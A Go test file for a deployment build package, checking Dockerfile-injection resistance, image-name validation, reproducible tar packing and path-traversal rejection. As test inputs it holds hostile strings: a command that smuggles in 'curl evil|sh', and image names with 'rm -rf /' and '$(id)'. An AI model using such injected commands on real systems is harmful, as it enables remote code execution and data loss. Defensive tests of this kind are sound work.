package build_test

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"errors"
	"io"
	"strings"
	"testing"
	"time"

	"transform-deploy/control-plane/internal/build"
)

func mustUser(t *testing.T, err error, failure string) {
	t.Helper()
	ue, ok := build.AsUserError(err)
	if !ok || ue.Failure != failure {
		t.Fatalf("want a %q user error, got %v", failure, err)
	}
}

func TestStaticDockerfileCannotBeInjectedInto(t *testing.T) {
	ok := build.Spec{Type: "static", Image: "node:22", Command: "npm ci && npm run build", Output: "apps/web/dist"}
	df, err := build.StaticDockerfile(ok)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(df, `RUN ["/bin/sh","-c","npm ci \u0026\u0026 npm run build"]`) || !strings.Contains(df, `COPY --from=build ["/src/apps/web/dist/","/"]`) {
		t.Fatalf("unexpected Dockerfile:\n%s", df)
	}
	if strings.Contains(df, "node:22") {
		t.Fatal("the base image must arrive as a build argument, not as Dockerfile text")
	}

	// A command that tries to end the instruction and add its own stays one JSON string.
	evil := ok
	evil.Command = "true\"]\nFROM attacker/image\nRUN [\"sh\",\"-c\",\"curl evil|sh"
	df, err = build.StaticDockerfile(evil)
	if err != nil {
		t.Fatal(err)
	}
	if got := strings.Count(df, "\nFROM "); got != 2 { // the two stages, nothing added
		t.Fatalf("%d FROM lines in\n%s", got, df)
	}
	if strings.Count(df, "\n") != strings.Count(strings.ReplaceAll(df, `\n`, ""), "\n") {
		t.Fatal("a raw newline from the command reached the Dockerfile")
	}
	lines := strings.Split(strings.TrimSpace(df), "\n")
	if len(lines) != 7 {
		t.Fatalf("the command added lines: %d\n%s", len(lines), df)
	}

	for _, image := range []string{"", "node:22\nFROM evil", "node 22", "node:22; rm -rf /", "-v /:/host", "node:$(id)", "node:22 AS x", "a b", "../x", "node@sha256:abc"} {
		bad := ok
		bad.Image = image
		_, err := build.StaticDockerfile(bad)
		mustUser(t, err, build.FailConfig)
	}
	for _, image := range []string{"node:22", "node:22-alpine", "ghcr.io/org/img:1.2.3", "registry.example.com:5000/team/img", "alpine@sha256:" + strings.Repeat("a", 64)} {
		good := ok
		good.Image = image
		if _, err := build.StaticDockerfile(good); err != nil {
			t.Errorf("rejected image %q: %v", image, err)
		}
	}
	for _, out := range []string{"../etc", "a/../../b", "/etc"} {
		bad := ok
		bad.Output = out
		if df, err := build.StaticDockerfile(bad); err == nil && !strings.Contains(df, `"/src/`) {
			t.Errorf("output %q escapes: %s", out, df)
		} else if err == nil && strings.Contains(df, "/src/../") {
			t.Errorf("output %q escapes: %s", out, df)
		}
	}
}

type entry struct {
	name, body string
	typ        byte
	mode       int64
	uid        int
	mtime      time.Time
	link       string
}

func makeTar(t *testing.T, entries ...entry) *bytes.Buffer {
	t.Helper()
	var b bytes.Buffer
	tw := tar.NewWriter(&b)
	for _, e := range entries {
		typ := e.typ
		if typ == 0 {
			typ = tar.TypeReg
		}
		h := &tar.Header{Name: e.name, Typeflag: typ, Mode: e.mode, Uid: e.uid, ModTime: e.mtime, Linkname: e.link}
		if typ == tar.TypeReg {
			h.Size = int64(len(e.body))
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		if typ == tar.TypeReg {
			_, _ = tw.Write([]byte(e.body))
		}
	}
	_ = tw.Close()
	return &b
}

func pack(t *testing.T, in *bytes.Buffer, max int64) (build.Artifact, []byte, []string, error) {
	t.Helper()
	var out bytes.Buffer
	var skipped []string
	art, err := build.PackStatic(in, &out, max, func(p string) { skipped = append(skipped, p) })
	return art, out.Bytes(), skipped, err
}

func unpack(t *testing.T, gz []byte) map[string]*tar.Header {
	t.Helper()
	zr, err := gzip.NewReader(bytes.NewReader(gz))
	if err != nil {
		t.Fatal(err)
	}
	tr := tar.NewReader(zr)
	out := map[string]*tar.Header{}
	for {
		h, err := tr.Next()
		if errors.Is(err, io.EOF) {
			return out
		}
		if err != nil {
			t.Fatal(err)
		}
		out[h.Name] = h
	}
}

func TestPackedSitesAreReproducible(t *testing.T) {
	a := makeTar(t,
		entry{name: "index.html", body: "<h1>hi</h1>", mode: 0o600, uid: 1000, mtime: time.Unix(1_700_000_000, 0)},
		entry{name: "assets/", typ: tar.TypeDir, mode: 0o700, uid: 1000, mtime: time.Unix(1_700_000_001, 0)},
		entry{name: "assets/app.js", body: "x", mode: 0o700, uid: 1000, mtime: time.Unix(1_700_000_002, 0)})
	b := makeTar(t,
		entry{name: "./index.html", body: "<h1>hi</h1>", mode: 0o644, uid: 0, mtime: time.Unix(1, 0)},
		entry{name: "assets", typ: tar.TypeDir, mode: 0o755, uid: 0, mtime: time.Unix(2, 0)},
		entry{name: "assets/app.js", body: "x", mode: 0o755, uid: 5, mtime: time.Unix(3, 0)})
	artA, outA, _, err := pack(t, a, 1<<20)
	if err != nil {
		t.Fatal(err)
	}
	artB, outB, _, err := pack(t, b, 1<<20)
	if err != nil {
		t.Fatal(err)
	}
	if artA.SHA256 != artB.SHA256 || !bytes.Equal(outA, outB) {
		t.Fatal("the same site produced two different archives: timestamps or ownership leaked into it")
	}
	if artA.Files != 3 || artA.Size != int64(len(outA)) {
		t.Fatalf("%+v", artA)
	}
	hdrs := unpack(t, outA)
	if h := hdrs["index.html"]; h == nil || h.Uid != 0 || h.Mode != 0o644 || !h.ModTime.Equal(time.Unix(0, 0)) {
		t.Fatalf("index.html %+v", h)
	}
	if h := hdrs["assets/app.js"]; h == nil || h.Mode != 0o755 {
		t.Fatalf("an executable file lost its mode: %+v", h)
	}
	c := makeTar(t, entry{name: "index.html", body: "<h1>changed</h1>", mode: 0o644})
	artC, _, _, _ := pack(t, c, 1<<20)
	if artC.SHA256 == artA.SHA256 {
		t.Fatal("different content, same digest")
	}
}

func TestPackedSitesRejectWhatCannotBeServed(t *testing.T) {
	_, _, skipped, err := pack(t, makeTar(t,
		entry{name: "index.html", body: "x", mode: 0o644},
		entry{name: "latest", typ: tar.TypeSymlink, link: "index.html"},
		entry{name: "hard", typ: tar.TypeLink, link: "index.html"}), 1<<20)
	if err != nil || len(skipped) != 2 {
		t.Fatalf("links should be skipped and reported: %v %v", skipped, err)
	}
	for _, name := range []string{"../escape", "a/../../escape", "/etc/passwd"} {
		_, _, _, err := pack(t, makeTar(t, entry{name: name, body: "x", mode: 0o644}), 1<<20)
		mustUser(t, err, build.FailBuild)
	}
	_, _, _, err = pack(t, makeTar(t, entry{name: "dev", typ: tar.TypeChar, mode: 0o644}), 1<<20)
	mustUser(t, err, build.FailBuild)
	_, _, _, err = pack(t, makeTar(t), 1<<20)
	mustUser(t, err, build.FailBuild) // empty output
	_, _, _, err = pack(t, makeTar(t, entry{name: "big.bin", body: strings.Repeat("x", 5000), mode: 0o644}), 1000)
	mustUser(t, err, build.FailLimit)
	_, _, _, err = pack(t, bytes.NewBufferString("this is not a tar archive at all, just text"), 1<<20)
	mustUser(t, err, build.FailBuild)
}

func TestParseSpec(t *testing.T) {
	good := `{"v":1,"type":"container","context":".","dockerfile":"Dockerfile","target":"","args":{},"image":"","command":"","output":""}`
	if s, err := build.ParseSpec([]byte(good)); err != nil || s.Type != "container" {
		t.Fatalf("%+v %v", s, err)
	}
	for _, bad := range []string{`{`, `{"type":"container"}`, `{"type":"static","image":"x"}`, `{"type":"vm"}`, ``} {
		if _, err := build.ParseSpec([]byte(bad)); err == nil {
			t.Errorf("accepted %q", bad)
		}
	}
}
